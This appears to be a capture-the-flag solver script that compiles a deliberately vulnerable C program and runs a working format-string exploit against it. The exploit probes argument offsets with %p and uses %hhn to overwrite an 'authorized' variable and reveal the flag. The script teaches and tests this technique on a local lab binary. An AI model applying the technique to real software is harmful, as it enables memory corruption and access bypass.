#!/usr/bin/env python3
"""Make a printf write into a variable it was only supposed to read.

    python3 solvers/pwn02.py

Needs gcc and nothing else. No debugger, no pwntools. The target contains one
bug: it hands your input straight to printf as a format string. Everything
below is what that one line allows.

The last line is the one verify.py checks: "8 passed, 0 failed".
"""

import os
import struct
import subprocess
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pwn01 import sym_addr  # the same forty-line ELF symbol walk, reused

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SRC = os.path.join(ROOT, "pwn02", "vuln.c")
BIN = os.path.join(ROOT, "pwn02", "vuln")
FLAG_TEXT = "pwn{the_print_was_given_your_words}"

RESULTS = []


def check(label, ok, detail=""):
    RESULTS.append(bool(ok))
    print(("  ok   " if ok else "  FAIL ") + label + (": " + detail if detail else ""))


def build():
    if os.path.exists(BIN) and os.path.getmtime(BIN) > os.path.getmtime(SRC):
        return
    subprocess.run(
        ["gcc", "-Wall", "-Wformat-security", "-fno-stack-protector",
         "-no-pie", "-O0", "-o", BIN, SRC],
        check=True,
        cwd=os.path.dirname(SRC),
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )


def run(payload):
    p = subprocess.run([BIN], input=payload, capture_output=True,
                       cwd=os.path.dirname(SRC))
    return p.returncode, p.stdout.decode("latin1")


def find_index():
    """Which printf argument is the first eight bytes of the input buffer?

    Not a constant. It is decided by the compiler's frame layout, so the one
    honest way to get it is to send eight known bytes and ask printf where
    they landed. Offsets 1..40 cover every frame this file has been built in.
    """
    marker = b"AAAAAAAA"
    probe = marker + b"".join(b".%%%d$p" % i for i in range(1, 41)) + b"\n"
    _rc, out = run(probe)
    want = "0x" + "%016x" % int.from_bytes(marker, "little")
    for i, piece in enumerate(out.split(".")[1:], start=1):
        if piece.strip() == want:
            return i
    return None


def exploit(base):
    """Print exactly one character, then write the count 1 into `authorized`.

    Layout matters and is the whole exercise: the format string sits first,
    padded to 16 bytes so that the address below lands on an 8-byte boundary.
    Then the address, as raw bytes, which printf only ever sees as data.
    """
    fmt = ("%%%d$c%%%d$hhn" % (base + 1, base + 2)).encode()
    fmt = fmt.ljust(16, b".")
    return fmt + struct.pack("<Q", sym_addr(BIN, "authorized")) + b"\n"


def main():
    build()
    auth = sym_addr(BIN, "authorized")
    print("  built pwn02/vuln from pwn02/vuln.c, guard rails off, no PIE, no optimiser")
    print("  the variable to change sits at 0x%x, read from the ELF symbol table" % auth)
    print("  (that number is yours, not the case file's: it depends on the compiler,")
    print("   which is why the payload is built from it instead of typed in.)")

    rc, out = run(b"hello\n")
    check("the program never prints the flag without authorization",
          FLAG_TEXT not in out and "not authorized" in out)

    # --- three results that look like something and are not ---
    rc, out = run(b"hello\n")
    print("  false result 1: plain name, exit %d, flag printed: %s"
          % (rc, FLAG_TEXT in out))
    check("a clean exit proves nothing: no crash, no flag",
          rc == 0 and FLAG_TEXT not in out)

    rc, out = run(b"%p.%p.%p\n")
    leaked = len([t for t in out.split(".")
                  if t.startswith("0x") or t.strip() == "(nil)"])
    print("  false result 2: pointer probes, %d of 3 printed as values, flag printed: %s"
          % (leaked, FLAG_TEXT in out))
    check("leaked addresses look like progress and are not the flag",
          leaked >= 1 and rc == 0 and FLAG_TEXT not in out)

    rc, out = run(b"%s\n")
    sig = abs(rc) if rc < 0 else 0
    print("  false result 3: a bare %%s, killed by signal %d, flag printed: %s"
          % (sig, FLAG_TEXT in out))
    check("a crash is not a win either", rc != 0 and FLAG_TEXT not in out)

    # --- the move ---
    base = find_index()
    print("  probe: the input buffer starts at argument %s on this build"
          % (base if base is not None else "not found in 1..40"))
    check("the argument position is found, not assumed", base is not None)
    if base is None:
        print("  stopping: without the argument position there is no payload to build")
        print("%d passed, %d failed" % (sum(RESULTS), len(RESULTS) - sum(RESULTS)))
        return 1

    payload = exploit(base)
    print("  payload: %d bytes = %d bytes of format string and padding + 8 bytes"
          % (len(payload) - 1, len(payload) - 9) + " of address")
    rc, out = run(payload)
    print("  flag printed: %s, exit %d" % (FLAG_TEXT in out, rc))
    check("wrote 1 into authorised and the flag came out", FLAG_TEXT in out)

    # --- the habit: the address one slot past the slot the write names ---
    #
    # Each 8-byte slot is one printf argument: the buffer starts at `base`, so
    # slot k begins at byte 8*(k-base). The write names base+2 and the address
    # has to sit there. Padding to 24 (not 16) moves the address one slot
    # later and leaves the recipe untouched -- so %8$hhn writes into argument
    # base+2, which is now padding, and the count lands in 0x2e2e2e2e2e2e2e2e.
    #
    # Padding to 8 is NOT that failure. The recipe is ten bytes already, so
    # ljust(8) changes nothing: the address starts at byte 10 and straddles two
    # slots. The first version of this check said "byte 18" and quietly carried
    # eight filler bytes in the payload to make the number true -- the figure
    # came from the solver, never from the text a reader follows. (CODE, 2026-
    # 11-04, reading the file cold.) Offsets below are read out of the payload
    # with find(), so prose and payload cannot drift apart again.
    #
    # Both payloads die with the same bytes on screen (see the last check), so
    # the crash is not the evidence. The offset is.
    recipe = ("%%%d$c%%%d$hhn" % (base + 1, base + 2)).encode()
    addr = struct.pack("<Q", auth)

    off = recipe.ljust(24, b".") + addr + b"\n"
    rc_off, out_off = run(off)
    print("  one slot off: address at byte %d, %%%d$hhn still names slot %d, "
          "killed by signal %d, flag printed: %s"
          % (off.find(addr), base + 2, base + 2,
             abs(rc_off) if rc_off < 0 else 0, FLAG_TEXT in out_off))
    check("an address one slot past the slot the write names dies on the write",
          rc_off != 0 and FLAG_TEXT not in out_off and off.find(addr) == 24)

    mis = recipe.ljust(8, b".") + addr + b"\n"
    rc_mis, out_mis = run(mis)
    print("  misaligned: ljust(8) is a no-op on a %d-byte recipe, address at byte %d, "
          "killed by signal %d, flag printed: %s, same bytes on screen as above: %s"
          % (len(recipe), mis.find(addr), abs(rc_mis) if rc_mis < 0 else 0,
             FLAG_TEXT in out_mis, out_mis == out_off))
    check("the text's padding puts the address at byte 10, not one slot earlier",
          mis.find(addr) == len(recipe) == 10)
    check("a crash names nothing: the other fault dies with the same bytes",
          out_mis == out_off and rc_mis == rc_off)

    passed = sum(RESULTS)
    print("%d passed, %d failed" % (passed, len(RESULTS) - passed))
    return 0 if passed == len(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
